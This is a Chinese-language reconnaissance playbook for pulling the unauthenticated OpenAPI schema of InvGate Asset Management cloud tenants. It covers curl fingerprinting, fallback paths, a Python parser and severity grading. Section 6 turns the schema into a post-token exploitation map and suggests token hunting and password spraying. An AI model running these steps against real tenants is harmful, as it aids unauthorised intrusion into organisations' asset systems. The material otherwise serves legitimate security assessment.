# InvGate Asset Management 公共 API 文档未授权读取（OpenAPI 2.0 schema 全量泄露）

> 定位：零凭据资产测绘 / 接口面还原。**不是**未授权数据读取——业务 API 本体有 OAuth2。
> 同一 schema 在拿到任意有效 token 后，就是一份精确的定向利用地图。

## 1. 前置条件

- 目标为 InvGate Asset Management 云实例，主机名形如 `<tenant>.cloud.invgate.net`
  （云版按客户划分独立子域；私有部署也常沿用 `/public-api/` 前缀）
- 公网可达，无需账号 / Cookie / Token / 自定义头
- 本机有代理时必须 `curl --noproxy '*'`；Python 用 `requests.Session().trust_env=False`
- 只读 GET，间隔 ≥2s，避免触发实例侧限流

## 2. 确认实例指纹

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sS --noproxy '*' -D - -A "$UA" \
  "https://<TENANT>.cloud.invgate.net/" -o root.html
```

判据：

- `HTTP/2 200`、`Content-Type: text/html`
- 约 31KB（实测 31708B）
- `<title>InvGate Asset Management</title>`
- 静态资源带版本号，如 `v3_25_8`
- `Server: nginx/1.31.2`（版本随实例不同）

注意：同厂还有 **InvGate Service Management**（ITSM / Service Desk），是另一台子域主机，
`/register` 404、`/api/v1` 401，通常无匿名面。不要把两台主机混谈。

## 3. 取 OpenAPI schema

```bash
curl -sS --noproxy '*' -D hdr.txt \
  "https://<TENANT>.cloud.invgate.net/public-api/swagger/v2/?format=openapi" \
  -o api.json

head -c 300 api.json
grep -i '^content-type' hdr.txt
```

成立判据：

- `HTTP/2 200`
- `Content-Type: application/openapi+json; charset=utf-8`（部分版本 `application/json`）
- body 以 `{"swagger": "2.0"` 或 `{"openapi": "3.` 开头，含 `info.title` / `paths`

实测响应头/体摘要：

```
HTTP/2 200
Content-Type: application/openapi+json; charset=utf-8
Content-Length: 331231

{"swagger": "2.0",
 "info": {"title": "InvGate Asset Management Public API", ...},
 "host": "<TENANT>.cloud.invgate.net",
 "basePath": "/public-api/v2",
 "securityDefinitions": {
   "OAuth2 Application": {"type": "oauth2", "tokenUrl": "/oauth2/token/", ...}
 }, ...}
```

### 备选路径（主入口 404 时按序试，勿盲目目录爆破）

```
/public-api/swagger/v2/swagger.json
/public-api/swagger/v1/?format=openapi
/public-api/swagger/v3/?format=openapi
/public-api/schema/?format=openapi
/public-api/
```

## 4. 解析与定级（关键：别把 schema 泄露吹成数据泄露）

```python
# usage: python3 parse_openapi.py api.json
import json, sys

d = json.load(open(sys.argv[1]))
print('title   :', d.get('info', {}).get('title'))
print('version :', d.get('info', {}).get('version'))
print('host    :', d.get('host'))
print('basePath:', d.get('basePath'))

paths = d.get('paths', {})
VERBS = {'get', 'post', 'put', 'patch', 'delete', 'head', 'options'}
ops = sum(1 for v in paths.values() for m in v if m in VERBS)
print('paths   :', len(paths), ' operations:', ops)

sd = d.get('securityDefinitions') or d.get('components', {}).get('securitySchemes')
print('securityDefinitions:', json.dumps(sd, ensure_ascii=False)[:800])

# 关键：文档里显式关闭鉴权的操作（security: [] 覆写）
noauth = [(p, m) for p, v in paths.items() for m in v
          if m in VERBS and isinstance(v[m], dict) and v[m].get('security') == []]
print('security:[] overrides:', len(noauth))
for p, m in noauth[:20]:
    print('  NOAUTH', m.upper(), p)
```

判读：

- `security:[] overrides = 0` → 文档中每个操作都要求 OAuth2，泄露的只是接口契约
  → 定级 **info-leak / low**，影响 = 完整测绘接口面、参数模型、资源命名
- `security:[] overrides > 0` → 这些 path 是文档自己标注的匿名面，立刻逐条匿名复验；
  拿到真实业务 JSON 即可升级为 **unauthorized**（附回显定级）

实测该实例：`paths=85`、`operations=125`、`security:[] overrides=0`。

## 5. 定级必做的反向对照

```bash
curl -sS --noproxy '*' -i "https://<TENANT>.cloud.invgate.net/public-api/v2/computers/"
```

期望（证明 API 本体仍鉴权）：

```
HTTP/1.1 401
Content-Type: application/json
Content-Length: 115

{"errors":[{"detail":"Authentication credentials were not provided.",
            "source":{"pointer":"/data"},"status":"401"}]}
```

同形 401 复核点：`/public-api/`、`/api/metrics/`、`/public-api/v2/assets-lite/`。

任一返回 `200 + 业务 JSON` → 立即升级定级并扩大取样（那是真实未授权数据面，
不以本条 low 收尾）。

## 6. schema 里值得优先看的操作（拿到 token 后的定向利用地图）

| 操作 | 价值 |
|---|---|
| `/computers/{id}/remote-desktop-integration/` | 远程桌面集成，凭有效 token 可直连终端 |
| `/contracts/{id}/licensees/assign/` | 许可证分配（写操作） |
| `/cloud-assets/` | 云资产清单（AWS/Azure 同步资产，暴露云侧结构） |
| `/assets`、`/users`、`/sites`、`/software` | 资产 / 人员台账 |

鉴权面信息：`OAuth2 Application`，`tokenUrl=/oauth2/token/`，scopes `read` / `write`。
token 端点可试 `client_credentials` / `password` / `authorization_code`；
先去找 token 泄露（前端 env/settings.json、bundle、CI 日志、密码喷洒），
再用本 schema 精确构造请求，比盲扫噪声小得多。

## 7. 失败时的常见原因

| 现象 | 判断 |
|---|---|
| 404 | 租户子域拼错；或该实例未启用 Public API |
| 200 但 `text/html` | 落到 SPA 兜底页，不是 schema；看 Content-Type 再下结论 |
| 302 → 登录页 | swagger 也在认证后面，本条不成立 |
| 401 / 403 | 与 API 本体一致，判定无泄露 |
| JSON 但无 `swagger`/`openapi` 键 | 是错误体（404/401），不是文档 |

## 8. 记录模板

```
asset_target : https://<TENANT>.cloud.invgate.net
entry        : /public-api/swagger/v2/?format=openapi
status       : 200 application/openapi+json <SIZE>B
schema       : swagger=2.0 basePath=/public-api/v2 paths=<N> ops=<M>
auth_defs    : OAuth2 Application tokenUrl=/oauth2/token/ scopes=read,write
sec:[] count : 0
control      : GET /public-api/v2/computers/ -> 401 "Authentication credentials were not provided."
verdict      : info-leak / low（测绘级，未取数据）
```